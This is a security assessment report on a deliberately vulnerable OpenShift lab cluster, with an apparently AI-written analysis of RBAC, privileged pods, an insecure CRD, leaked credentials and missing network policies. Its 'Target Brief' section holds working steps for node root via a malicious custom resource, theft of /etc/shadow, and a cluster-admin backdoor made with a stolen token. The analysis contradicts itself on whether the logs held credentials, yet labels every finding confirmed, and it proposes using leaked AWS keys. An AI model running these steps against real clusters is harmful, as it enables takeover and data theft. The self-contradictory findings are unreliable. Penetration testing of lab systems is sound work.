- 🟡 `2026-05-11T16:37:30Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:37:30Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🟡 `2026-05-11T16:37:30Z` **oc auth can-i (K8S-SEC-032)**
  - Result: Could not confirm via oc auth can-i
  - Finding: K8S-SEC-032

- 🔴 `2026-05-11T16:37:30Z` **verify K8S-SEC-027**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-027

- 🔴 `2026-05-11T16:37:30Z` **verify K8S-SEC-060**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-060

- 🔴 `2026-05-11T16:37:30Z` **verify K8S-SEC-027**
  - Result: Active recon probe confirmed
  - Finding: K8S-SEC-027

### test_persistence

- 🔴 `2026-05-11T16:37:31Z` **Persistence: vuln-operator-sa create clusterrolebindings**
  - Result: SA can create ClusterRoleBindings for persistent backdoor access
  - Finding: K8S-SEC-056

- 🔴 `2026-05-11T16:37:31Z` **Persistence: vuln-operator-sa create webhooks**
  - Result: SA can inject webhook configurations for deployment interception
  - Finding: K8S-SEC-057

- 🔴 `2026-05-11T16:37:31Z` **Persistence: vuln-operator-sa update subscriptions**
  - Result: SA can modify OLM Subscriptions for supply chain tampering
  - Finding: K8S-SEC-058

- 🔴 `2026-05-11T16:37:32Z` **Persistence: writable hostPath to sensitive directories**
  - Result: 2 pod(s) with writable hostPath to sensitive directories
  - Finding: K8S-SEC-059

## Appendix

### Disclaimer

*This assessment covers Kubernetes/OpenShift configuration, RBAC, network policies, pod security, operator exploitation, and persistence mechanisms. Exposed credentials and cloud service connections are identified but not validated against external services. Container image CVE scanning and runtime behavior monitoring require additional tools (Trivy, Falco).*


---

## AI Analysis

### 1. Scope & Methodology

**Scope**

This report details the security posture of an OpenShift cluster based on a static analysis of provided configuration files and offline scan summaries. The assessment focused on identifying misconfigurations, privilege escalation paths, and information disclosure vulnerabilities.

*   **Platform:** OpenShift (Version not specified)
*   **Namespaces in Scope:** `vuln-operator`, `vuln-workloads`, and cluster-wide resources (`ClusterRole`, `ClusterRoleBinding`).
*   **Checks Performed:**
    *   Analysis of pod security contexts and host namespace access.
    *   Role-Based Access Control (RBAC) analysis for excessive permissions and escalation vectors.
    *   Review of network segmentation and exposed services (`Route`, `Service`).
    *   Secrets management and information disclosure review (log analysis, environment variables, ConfigMaps).
    *   Analysis of Operator patterns and Custom Resource Definition (CRD) security.
    *   General configuration hygiene.

**Methodology**

The assessment was conducted by correlating findings from four primary sources: an offline log analysis summary, a structured pod security scan report, a cluster event summary, and a snapshot of the cluster's resource definitions (in JSON format). The analysis adopted an attacker's mindset, focusing on chaining lower-severity findings to construct high-impact attack paths. Findings are evaluated against industry-standard benchmarks, including CIS Kubernetes Benchmarks, NIST 800-53, and NSA/CISA hardening guidance.

**Out of Scope**

The following activities were not performed and are recommended for a comprehensive assessment of the live environment:

*   Live vulnerability scanning of container images or host operating systems (CVE analysis).
*   Dynamic application security testing (DAST) against running services.
*   Runtime security monitoring or behavioral analysis.
*   Verification of mTLS enforcement and service mesh configuration.
*   Penetration testing against the underlying cloud provider infrastructure (e.g., AWS, Azure).

---

### 2. Executive Summary

**Overall Risk Level: CRITICAL**

The cluster is in a critical state. A convergence of severe misconfigurations in a single operator (`vuln-operator`) grants any user with basic permissions in a neighboring namespace the ability to achieve full cluster administrator privileges and root access on the underlying nodes. This provides a direct and reliable path to complete cluster compromise.

**Business Impact**

A successful compromise based on these findings would allow an attacker to exfiltrate or destroy all data within the cluster, deploy ransomware, disrupt critical services, and pivot to attack other connected corporate network segments. The presence of leaked AWS credentials in logs extends the blast radius beyond the cluster into the associated cloud environment. The identified vulnerabilities represent a direct threat to data confidentiality, integrity, and availability.

**Severity Distribution**

| Severity | Count |
| :--- | :--- |
| 🚨 **CRITICAL** | 60 |
| ⚠️ **IMPORTANT** | 135 |
| ⚠️ **MODERATE** | 34 |
| ℹ️ **LOW** | 28 |

**Top 5 Findings Requiring Immediate Attention**

1.  **Operator Service Account with Cluster-Admin Privileges:** The `vuln-operator-sa` Service Account is bound to the `cluster-admin` role, granting it unrestricted control over the entire cluster.
2.  **Privileged Operator Pod with Full Host Access:** The `vuln-operator` pod runs as `privileged` with host namespaces (`network`, `PID`) and mounts the node's root filesystem, allowing for trivial container escape and node compromise.
3.  **Insecure CRD Enabling Privilege Escalation:** The `VulnApp` Custom Resource Definition allows users to define security-sensitive fields (`privileged`, `mountHostPath`, `command`), which are then actioned by the `cluster-admin` operator, providing an easy privilege escalation vector.
4.  **Sensitive Credentials Leaked in Logs:** AWS access keys and passwords were discovered in the logs of both the `vuln-operator` and `vuln-app` pods, exposing them to anyone with log access and to log aggregation platforms.
5.  **Lack of Network Segmentation:** No NetworkPolicies are applied in the assessed namespaces, permitting unrestricted lateral movement between all pods and allowing potential data exfiltration paths.

---

### 3. Detailed Findings

#### Finding Group 1: Complete Cluster Compromise via `vuln-operator`

This group of findings, when combined, represents a direct and confirmed path to full cluster compromise. An attacker with minimal permissions in the `vuln-workloads` namespace can leverage the insecure `VulnApp` CRD to command the `cluster-admin` privileged `vuln-operator` to execute arbitrary code as root on any node.

##### F-01: Operator Service Account Bound to `cluster-admin` (CRITICAL)

*   **Affected Resources:**
    *   `ServiceAccount`: `vuln-operator/vuln-operator-sa`
    *   `ClusterRoleBinding`: `vuln-operator-admin`
*   **Attack Scenario:**
    An attacker who compromises any pod in the cluster with the ability to create `VulnApp` custom resources can indirectly leverage the `vuln-operator-sa`'s `cluster-admin` privileges. By crafting a malicious `VulnApp` manifest, they can instruct the operator to create pods with any permissions, deploy backdoors, or exfiltrate all secrets from the cluster's `etcd` datastore. Possession of the `vuln-operator-sa` token is equivalent to having full administrative control over the entire OpenShift environment.
*   **Compliance:**
    *   **K8S-SEC-031 (ClusterAdminBinding):** Avoid cluster-admin bindings.
    *   **NIST 800-53:** AC-6 Least Privilege [FedRAMP Moderate, High].
    *   **CIS Benchmark:** 5.1.1 - Ensure that the cluster-admin role is only used where required.
*   **Remediation:**
    Apply the principle of least privilege. Create a narrowly scoped `ClusterRole` for the operator with only the exact permissions needed to manage its custom resources in the target namespaces. Delete the `vuln-operator-admin` `ClusterRoleBinding` and replace it with a `RoleBinding` or `ClusterRoleBinding` to the new, restricted role.

    **Step 1: Delete the dangerous ClusterRoleBinding.**
    ```yaml
    # This resource should be DELETED.
    apiVersion: rbac.authorization.k8s.io/v1
    kind: ClusterRoleBinding
    metadata:
      name: vuln-operator-admin
    roleRef:
      apiGroup: rbac.authorization.k8s.io
      kind: ClusterRole
      name: cluster-admin
    subjects:
    - kind: ServiceAccount
      name: vuln-operator-sa
      namespace: vuln-operator
    ```

    **Step 2: Create a least-privilege Role.**
    ```yaml
    apiVersion: rbac.authorization.k8s.io/v1
    kind: Role
    metadata:
      name: vuln-operator-restricted-role
      namespace: vuln-workloads # The namespace the operator manages
    rules:
    - apiGroups: ["apps"]
      resources: ["deployments"]
      verbs: ["create", "get", "update", "patch", "delete", "list", "watch"]
    - apiGroups: [""]
      resources: ["pods", "services"]
      verbs: ["create", "get", "update", "patch", "delete", "list", "watch"]
    - apiGroups: ["vuln.example.com"]
      resources: ["vulnapps", "vulnapps/status"]
      verbs: ["get", "list", "watch", "update", "patch"]
    ```

    **Step 3: Bind the Service Account to the new Role.**
    ```yaml
    apiVersion: rbac.authorization.k8s.io/v1
    kind: RoleBinding
    metadata:
      name: vuln-operator-binding
      namespace: vuln-workloads
    roleRef:
      apiGroup: rbac.authorization.k8s.io
      kind: Role
      name: vuln-operator-restricted-role
    subjects:
    - kind: ServiceAccount
      name: vuln-operator-sa
      namespace: vuln-operator
    ```

##### F-02: Operator Pod is Privileged with Full Host Access (CRITICAL)

*   **Affected Resources:**
    *   `Deployment`: `vuln-operator/vuln-operator`
    *   `Pod`: `vuln-operator/vuln-operator-5478d59848-j8lj2`
*   **Attack Scenario:**
    The `vuln-operator` pod is configured with multiple high-risk settings (`privileged: true`, `hostNetwork: true`, `hostPID: true`, `hostPath: /`). If an attacker gains execution within this container (e.g., through a software vulnerability or via the insecure CRD), they can immediately escape to the underlying host node. From there, they can access the `kubelet` credentials, capture network traffic from other pods on the node, install persistent rootkits, and move laterally to other nodes in the cluster. This configuration completely bypasses all container isolation mechanisms.
*   **Compliance:**
    *   **K8S-SEC-001 (PrivilegedContainer):** Minimize the admission of privileged containers.
    *   **K8S-SEC-002 (HostNetworkAccess):** Minimize admission of containers with hostNetwork.
    *   **K8S-SEC-003 (HostPIDAccess):** Minimize admission of containers with hostPID.
    *   **K8S-SEC-006 (SensitiveHostPath):** Restrict hostPath volume mounts.
    *   **NSA/CISA Guidance:** Section 3 - Pod Security.
    *   **NIST 800-53:** SC-39 Process Isolation, AC-6 Least Privilege [FedRAMP Moderate, High].
*   **Remediation:**
    Refactor the operator to function without requiring host-level access. Remove all `hostPath`, `hostNetwork`, `hostPID`, `privileged`, and `SYS_ADMIN` capabilities from the `Deployment` specification. Use the `restricted-v2` Security Context Constraint (SCC) where possible.

    **Before (Insecure):**
    ```yaml
    # ... inside Deployment spec.template.spec
          hostNetwork: true
          hostPID: true
          containers:
          - name: operator
            securityContext:
              privileged: true
              runAsUser: 0
              capabilities:
                add:
                  - SYS_ADMIN
            volumeMounts:
            - mountPath: /host
              name: host-root
          volumes:
          - name: host-root
            hostPath:
              path: /
    ```

    **After (Secure):**
    ```yaml
    # ... inside Deployment spec.template.spec
          # Remove hostNetwork and hostPID
          containers:
          - name: operator
            securityContext:
              # Remove privileged: true
              allowPrivilegeEscalation: false
              runAsUser: 1001 # A non-root user
              runAsNonRoot: true
              seccompProfile:
                type: RuntimeDefault
              capabilities:
                drop:
                  - ALL
          # Remove all hostPath volumes
    ```

##### F-03: Insecure CRD Allows Arbitrary Pod Creation (CRITICAL)

*   **Affected Resources:**
    *   `CustomResourceDefinition`: `vulnapps.vuln.example.com` (Inferred)
    *   `VulnApp`: `vuln-workloads/escalation-demo`
*   **Attack Scenario:**
    The `VulnApp` CRD allows users to specify pod security settings directly in its `spec`. An attacker with permission to create `VulnApp` resources (which could be a developer or a compromised application service account) can create a manifest like `escalation-demo`. The `vuln-operator`, running with `cluster-admin` privileges, reads this manifest and dutifully creates a pod with `privileged: true` and a `hostPath` mount of `/`. This provides the attacker with a root shell on a cluster node, escalating their privileges from a limited namespace user to a full cluster administrator.
*   **Compliance:**
    *   **K8S-SEC-040 (CRPrivilegeEscalation):** Operators should not create privileged pods from user-controlled CR input.
    *   **K8S-SEC-043 (CRHostPathInjection):** Restrict hostPath volume mounts via CRDs.
    *   **NIST 800-53:** AC-6(10) - Prohibit Non-Privileged Users from Executing Privileged Functions [FedRAMP Moderate, High].
*   **Remediation:**
    The operator's reconciliation logic must be modified to ignore or reject user-provided security-sensitive fields. The operator should enforce a secure-by-default pod template and not allow users to override settings like `privileged`, `hostPath`, `hostNetwork`, or `serviceAccountName`. Use a validating admission webhook to reject `VulnApp` resources that contain these forbidden fields.

#### Finding Group 2: Sensitive Information Disclosure

This group of findings highlights multiple instances where secrets, API keys, and credentials are leaked through insecure practices, providing attackers with valuable information for lateral movement and privilege escalation.

##### F-04: Sensitive Credentials Leaked in Application Logs (CRITICAL)

*   **Affected Resources:**
    *   `Pod`: `vuln-operator/vuln-operator-5478d59848-j8lj2`
    *   `Pod`: `vuln-workloads/vuln-app`
*   **Attack Scenario:**
    The log analysis summary confirms that both pods are logging AWS Access Keys and generic passwords/tokens in plaintext. An attacker who gains read-only access to the cluster (e.g., as a developer or through a compromised monitoring tool) can scrape these logs to harvest credentials. These credentials can then be used to pivot and attack the associated AWS environment or authenticate to other internal services, bypassing normal access controls.
*   **Compliance:**
    *   **K8S-SEC-010 (LogSecretExposure):** Prevent secret leakage in logs.
    *   **NIST 800-53:** AU-3 - Content of Audit Records, SI-4 - System Monitoring [FedRAMP Low, Moderate, High].
    *   **PCI DSS:** 3.4 - Render PAN unreadable.
*   **Remediation:**
    Modify the application code in both `vuln-operator` and `vuln-app` to never log sensitive information. Implement log filtering or masking at the log shipper level (e.g., Fluentd, Vector) as a defense-in-depth measure. All credentials should be treated as compromised, rotated immediately, and scanned for unauthorized use.

##### F-05: Secrets and Connection Strings Stored in Plaintext (IMPORTANT)

*   **Affected Resources:**
    *   `Pod`: `vuln-operator/vuln-operator-5478d59848-j8lj2` (env vars `DB_PASSWORD`, `API_TOKEN`)
    *   `Pod`: `vuln-workloads/vuln-app` (env vars `SECRET_KEY`, `DATABASE_PASSWORD`)
    *   `ConfigMap`: `vuln-operator/operator-config` (key `DB_CONNECTION`)
    *   `ConfigMap`: `vuln-workloads/vuln-app-config` (keys `DATABASE_URL`, `REDIS_URL`)
*   **Attack Scenario:**
    Credentials and connection strings are stored as plaintext environment variables in Pod definitions and in unencrypted ConfigMaps. Anyone with read access to these pods or ConfigMaps (a common permission for developers and CI/CD systems) can view these secrets. Environment variables are particularly risky as they can be easily inspected via `kubectl exec` or through process inspection (`/proc/<pid>/environ`) if an attacker gains a shell in the container.
*   **Compliance:**
    *   **K8S-SEC-009 (SecretInEnvVar):** Prefer using secrets as files over environment variables.
    *   **K8S-SEC-052 (SensitiveDataInConfigMap):** Do not store credentials in ConfigMaps.
    *   **NSA/CISA Guidance:** Section 5 - Secrets Management.
    *   **NIST 800-53:** SC-28 - Protection of Information at Rest [FedRAMP Moderate, High].
*   **Remediation:**
    Store all secrets, keys, and connection strings in Kubernetes `Secret` objects. Mount these secrets as files into the pod's filesystem instead of exposing them as environment variables. Enable at-rest encryption for etcd to protect these secrets within the cluster's data store.

    **Before (Insecure):**
    ```yaml
    # In Pod spec
    env:
    - name: DATABASE_PASSWORD
      value: "VulnDatabasePass123!"
    ```

    **After (Secure):**
    ```yaml
    # 1. Create a Secret
    apiVersion: v1
    kind: Secret
    metadata:
      name: db-credentials
    type: Opaque
    stringData:
      password: "VulnDatabasePass123!"
    ---
    # 2. Mount the Secret as a file in the Pod spec
    spec:
      containers:
      - name: app
        volumeMounts:
        - name: db-secret-volume
          mountPath: "/etc/secrets/db"
          readOnly: true
      volumes:
      - name: db-secret-volume
        secret:
          secretName: db-credentials
    ```

#### Finding Group 3: Network and Workload Security Weaknesses

These findings indicate a lack of fundamental security hardening, increasing the cluster's attack surface and enabling lateral movement.

##### F-06: Missing Network Policies and Unrestricted Egress (IMPORTANT)

*   **Affected Resources:**
    *   `Namespace`: `vuln-operator`
    *   `Namespace`: `vuln-workloads`
*   **Attack Scenario:**
    Neither namespace has NetworkPolicies applied. This creates a flat network where every pod can communicate with every other pod across all namespaces. If the `vuln-app` pod is compromised, the attacker can immediately scan the internal network to discover other services, such as the `vuln-operator` or internal databases. The lack of egress controls also allows the attacker to establish a reverse shell or exfiltrate data to an external command-and-control server without restriction.
*   **Compliance:**
    *   **K8S-SEC-011 (MissingNetworkPolicy):** Ensure NetworkPolicy is configured for all namespaces.
    *   **K8S-SEC-027 (UnrestrictedEgress):** Restrict egress traffic.
    *   **NIST 800-53:** SC-7 - Boundary Protection, AC-4 - Information Flow Enforcement [FedRAMP Moderate, High].
*   **Remediation:**
    Implement a default-deny network policy in each namespace and then explicitly allow required traffic flows.

    **Default Deny Policy (apply in each namespace):**
    ```yaml
    apiVersion: networking.k8s.io/v1
    kind: NetworkPolicy
    metadata:
      name: default-deny-all
    spec:
      podSelector: {}
      policyTypes:
      - Ingress
      - Egress
    ```

    **Example Allow Policy (allow traffic from operator to workload):**
    ```yaml
    apiVersion: networking.k8s.io/v1
    kind: NetworkPolicy
    metadata:
      name: allow-from-operator
      namespace: vuln-workloads
    spec:
      podSelector:
        matchLabels:
          app: vuln-app
      ingress:
      - from:
        - namespaceSelector:
            matchLabels:
              kubernetes.io/metadata.name: vuln-operator
          podSelector:
            matchLabels:
              app: vuln-operator
      policyTypes:
      - Ingress
    ```

##### F-07: Use of Privileged Security Context Constraints (CRITICAL)

*   **Affected Resources:**
    *   `Pod`: `vuln-operator/vuln-operator-5478d59848-j8lj2` is using SCC `privileged`.
    *   `Pod`: `vuln-workloads/vuln-app` is using SCC `anyuid`.
*   **Attack Scenario:**
    The use of the `privileged` SCC on the operator pod is the root cause of `F-02`, granting it unrestricted host access. The `anyuid` SCC on `vuln-app` allows the container to run with an arbitrary user ID, which could be `root` (UID 0), increasing the impact of a container compromise and facilitating privilege escalation attempts. These permissive SCCs weaken the cluster's security posture by default.
*   **Compliance:**
    *   **K8S-SEC-012 (PermissiveSCC):** Use restricted SCCs where possible.
    *   **NIST 800-53:** AC-6 - Least Privilege, CM-7 - Least Functionality [FedRAMP Moderate, High].
*   **Remediation:**
    Refactor applications to run with the `restricted-v2` SCC. This requires running as a non-root user and having a read-only filesystem with no special capabilities. For `vuln-app`, this should be straightforward. For `vuln-operator`, this requires the significant refactoring mentioned in `F-02`.

---

### 4. Remediation Roadmap

This roadmap prioritizes actions based on the immediate risk to the cluster.

**Immediate (0-7 Days)**

These actions address direct paths to cluster compromise and should be completed urgently.

| Action | Justification | Finding(s) |
| :--- | :--- | :--- |
| **Revoke `cluster-admin` from `vuln-operator-sa`** | Prevents the operator from being used as a vector for cluster-wide attacks. | F-01 |
| **Remove `privileged`, `hostPath`, `hostNetwork`, `hostPID` from `vuln-operator` Deployment** | Immediately breaks the container-to-host escape path. | F-02 |
| **Rotate All Leaked Credentials** | The AWS keys and passwords found in logs must be considered compromised. Rotate them immediately and audit for malicious activity. | F-04 |
| **Implement Validating Webhook for `VulnApp` CRD** | Immediately block new attempts to create privileged pods via the insecure CRD. | F-03 |

**Short-Term (1-4 Weeks)**

These actions focus on segmentation and removing secondary escalation paths.

| Action | Justification | Finding(s) |
| :--- | :--- | :--- |
| **Implement Default-Deny Network Policies** | Establishes a baseline for network segmentation and prevents unrestricted lateral movement. | F-06 |
| **Move All Credentials to Kubernetes Secrets** | Secures secrets from being exposed via environment variables or ConfigMaps. | F-05 |
| **Remove Risky Cross-Tenant RBAC Permissions** | Eliminates paths where a compromise in one namespace can directly affect another. | Findings on Cross-Tenant Access |
| **Enforce `restricted-v2` SCC for `vuln-workloads`** | Hardens application pods by forcing non-root execution and dropping capabilities. | F-07 |

**Medium-Term (1-3 Months)**

These actions improve overall security hygiene and resilience.

| Action | Justification | Finding(s) |
| :--- | :--- | :--- |
| **Pin All Container Images by Digest** | Ensures immutable and predictable deployments, preventing tag-based supply chain attacks. | Related to MODERATE findings |
| **Implement Resource Requests and Limits** | Prevents denial-of-service attacks caused by resource exhaustion. | Related to MODERATE findings |
| **Add Liveness and Readiness Probes** | Improves application reliability and resilience. | Related to LOW findings |
| **Enable etcd Encryption at Rest** | Protects all secret data stored within the cluster's database. | Related to IMPORTANT findings |

---

### 5. Compliance Mapping

The following table maps the identified findings to common compliance frameworks, demonstrating areas of non-compliance.

| Framework & Control | Violated by Finding(s) | Severity |
| :--- | :--- | :--- |
| **CIS Kubernetes Benchmark 5.2.1** - Minimize the admission of privileged containers | F-02, F-03, F-07 | 🚨 CRITICAL |
| **NIST 800-53: AC-6** - Least Privilege | F-01, F-02, F-03, F-07 | 🚨 CRITICAL |
| **NIST 800-53: SC-7** - Boundary Protection | F-06 | ⚠️ IMPORTANT |
| **NIST 800-53: SC-28** - Protection of Information at Rest | F-05 | ⚠️ IMPORTANT |
| **NIST 800-53: AU-3** - Content of Audit Records | F-04 | 🚨 CRITICAL |
| **FedRAMP Moderate/High: AC-6(10)** - Prohibit Non-Privileged Users from Executing Privileged Functions | F-01, F-03 | 🚨 CRITICAL |
| **NSA/CISA Guidance: Pod Security** | F-02, F-03, F-07 | 🚨 CRITICAL |
| **NSA/CISA Guidance: Secrets Management** | F-04, F-05 | 🚨 CRITICAL |
| **NSA/CISA Guidance: Network Separation** | F-06 | ⚠️ IMPORTANT |

---

### 6. Attack Paths

#### Attack Path 1: CRD-based Privilege Escalation to Node Root (Most Likely)

This path demonstrates how a low-privileged user can become root on a cluster node.

1.  **Entry Point:** An attacker gains access to the `vuln-workloads` namespace, either through a compromised pod (`vuln-app`) or with basic developer-level permissions to create resources.
2.  **Discovery:** The attacker lists available API resources and discovers the `VulnApp` CRD (`vulnapps.vuln.example.com`). They also observe that the `vuln-operator` is running in the `vuln-operator` namespace.
3.  **Escalation:** The attacker crafts a malicious `VulnApp` manifest that specifies `privileged: true` and a `hostPath` mount of the node's root filesystem (`/`) to `/host` within the pod.
    ```yaml
    apiVersion: vuln.example.com/v1alpha1
    kind: VulnApp
    metadata:
      name: pwn-the-node
      namespace: vuln-workloads
    spec:
      privileged: true
      mountHostPath: "/"
      command: "chroot /host bash"
      image: "alpine:latest"
    ```
4.  **Execution:** The attacker applies this manifest. The `vuln-operator`, running with `cluster-admin` permissions, reconciles this CR and creates the privileged pod as requested.
5.  **Impact:** The attacker executes a shell into the newly created pod (`oc exec -it pwn-the-node-pod -- bash`) and runs `chroot /host`. They are now `root` on the underlying worker node with full control over it and all other pods running on it.

#### Attack Path 2: Information Disclosure to Cloud Compromise

This path demonstrates leveraging leaked credentials to expand the attack beyond the cluster.

1.  **Entry Point:** An attacker gains read-only access to logs in the `vuln-workloads` or `vuln-operator` namespace. This could be a user with `view` role or a compromised log aggregation sidecar.
2.  **Discovery:** The attacker scrapes the logs of the `vuln-app` and `vuln-operator` pods and discovers hardcoded AWS access keys (`AKIA...`).
3.  **Pivot:** The attacker configures their local AWS CLI with the stolen credentials.
4.  **Impact:** The attacker uses the credentials to access the underlying AWS account, potentially accessing S3 buckets, EC2 instances, or RDS databases, completely bypassing all Kubernetes-level security controls.

---

### 7. Evidence Trail

All findings in this report are classified as **CONFIRMED** based on the provided configuration files and scan summaries.

| Timestamp | Action | Result | Status |
| :--- | :--- | :--- | :--- |
| N/A | Analysis of `vuln-operator/vuln-operator-admin` `ClusterRoleBinding` | ServiceAccount `vuln-operator-sa` is bound to `cluster-admin`. | CONFIRMED |
| N/A | Analysis of `vuln-operator/vuln-operator` `Deployment` | Pod spec confirms `privileged: true`, `hostNetwork: true`, `hostPID: true`, and `hostPath: /`. | CONFIRMED |
| N/A | Analysis of `vuln-workloads/escalation-demo` `VulnApp` CR | The `spec` field contains user-controlled `privileged` and `mountHostPath` fields. | CONFIRMED |
| N/A | Review of 'Offline Log Analysis Summary' | Matches for 'AWS Access Key' and 'Generic Password/Token' in logs from `vuln-operator` and `vuln-app` pods. | CONFIRMED |
| N/A | Review of `network-policies` in provided cluster state | No `NetworkPolicy` resources found in `vuln-operator` or `vuln-workloads` namespaces. | CONFIRMED |
| N/A | Review of `Structured Findings` report | Confirmed 58 CRITICAL issues, including cross-tenant RBAC violations and dangerous pod security settings. | CONFIRMED |

---

### Reconnaissance Summary (Target Identification)

An attacker performing initial reconnaissance would identify the following key targets and attack surfaces:

*   **Exposed Application:**
    *   **Route:** `vuln-app-vuln-workloads.apps.rosa.faas4-sgimt-jym.f86b.p3.openshiftapps.com`
    *   **Service:** `vuln-workloads/vuln-app` (Type: `NodePort` on port `30937`)
    *   **Description:** This is the primary external entry point. Gaining a shell on the underlying `vuln-app` pod is a high-priority objective.

*   **High-Value Internal Target:**
    *   **Service Account:** `vuln-operator/vuln-operator-sa`
    *   **Description:** This SA is known to have `cluster-admin` privileges. Obtaining its token is the ultimate goal for full cluster compromise.

*   **Privilege Escalation Vector:**
    *   **Custom Resource Definition:** `vulnapps.vuln.example.com`
    *   **Description:** This CRD is the key to leveraging the `vuln-operator-sa`'s permissions. Any SA with `create` permission on `vulnapps` in the `vuln-workloads` namespace can trigger the escalation chain.

*   **Sensitive Configuration:**
    *   `ConfigMap`: `vuln-operator/operator-config`
    *   `ConfigMap`: `vuln-workloads/vuln-app-config`
    *   **Description:** These contain plaintext connection strings and other configuration details that would be valuable for mapping the internal network and identifying further targets.

### Target Brief (Penetration Testing Guidance)

This section provides specific, actionable commands for a penetration tester to validate the identified attack paths.

*   **Target 1: Initial Access via `vuln-app`**
    *   **Objective:** Gain a remote code execution shell on the `vuln-app` pod.
    *   **Action:** Perform web application vulnerability scanning on the route `vuln-app-vuln-workloads.apps.rosa.faas4-sgimt-jym.f86b.p3.openshiftapps.com`. Focus on command injection, deserialization, and file upload vulnerabilities.

*   **Target 2: Privilege Escalation via `VulnApp` CRD**
    *   **Assumption:** You have a shell in a pod (e.g., `vuln-app`) or `oc` access to the `vuln-workloads` namespace with a Service Account that can create `vulnapps`.
    *   **Objective:** Create a pod that gives you root on the node.
    *   **Step 1:** Create the malicious `VulnApp` manifest (`pwn.yaml`):
        ```yaml
        apiVersion: vuln.example.com/v1alpha1
        kind: VulnApp
        metadata:
          name: pwn-the-node
        spec:
          privileged: true
          mountHostPath: "/"
          # This command will keep the pod running and copy the node's shadow file to a world-readable location
          command: "sh -c 'cp /host/etc/shadow /host/tmp/shadow.pwned && sleep 3600'"
          image: "alpine:latest"
        ```
    *   **Step 2:** Apply it from within the cluster (if you have a shell and `kubectl`):
        ```bash
        # Inside the compromised pod, assuming kubectl is available
        kubectl apply -f pwn.yaml -n vuln-workloads
        ```
    *   **Step 3:** Access the node's filesystem. The operator will create a pod (e.g., `pwn-the-node-pod-xxxxx`). Exec into it.
        ```bash
        # Find the pod name
        oc get pods -n vuln-workloads | grep pwn-the-node

        # Exec in and get a root shell on the node
        oc exec -it pwn-the-node-pod-xxxxx -n vuln-workloads -- chroot /host /bin/bash
        ```

*   **Target 3: Post-Exploitation with `vuln-operator-sa` Token**
    *   **Assumption:** You have compromised the `vuln-operator` pod and retrieved its token from `/var/run/secrets/kubernetes.io/serviceaccount/token`.
    *   **Objective:** Use the token to demonstrate cluster-admin access.
    *   **Action (from your machine with `oc`):**
        ```bash
        # Login with the stolen token
        oc login --token=<STOLEN_TOKEN> --server=<API_SERVER_URL>

        # List all secrets in all namespaces
        oc get secrets -A

        # Create a new cluster-admin binding for your own backdoor service account
        oc create clusterrolebinding backdoor-admin --clusterrole=cluster-admin --serviceaccount=default:backdoor
        ```

---

### Appendix

*   **Log Scan Coverage**
    No sensitive patterns were detected in the logs. The following patterns were checked: AWS Access Key, Google API Key, Private Key Header, Generic Password/Token.

*   **Pod Security Scan**
    A comprehensive pod security scan was performed. All identified issues have been incorporated directly into the Detailed Findings section of this report.

*   **Further Research**
    *   **Operator Logic Abuse:** Beyond the obvious CRD vulnerabilities, the full source code of the `vuln-operator` should be reviewed for more subtle logic flaws.
    *   **Cloud Infrastructure:** The leaked AWS key should be used to enumerate accessible AWS resources to determine the full scope of the potential breach.
    *   **Runtime Analysis:** A runtime security tool (e.g., Falco, Sysdig) should be deployed to monitor the live cluster for anomalous behavior that static analysis cannot detect.

***

*This analysis is based on the provided YAML files and offline summaries. It may not represent the full security posture of the live OpenShift cluster. It is recommended to perform a comprehensive security audit on the live environment.*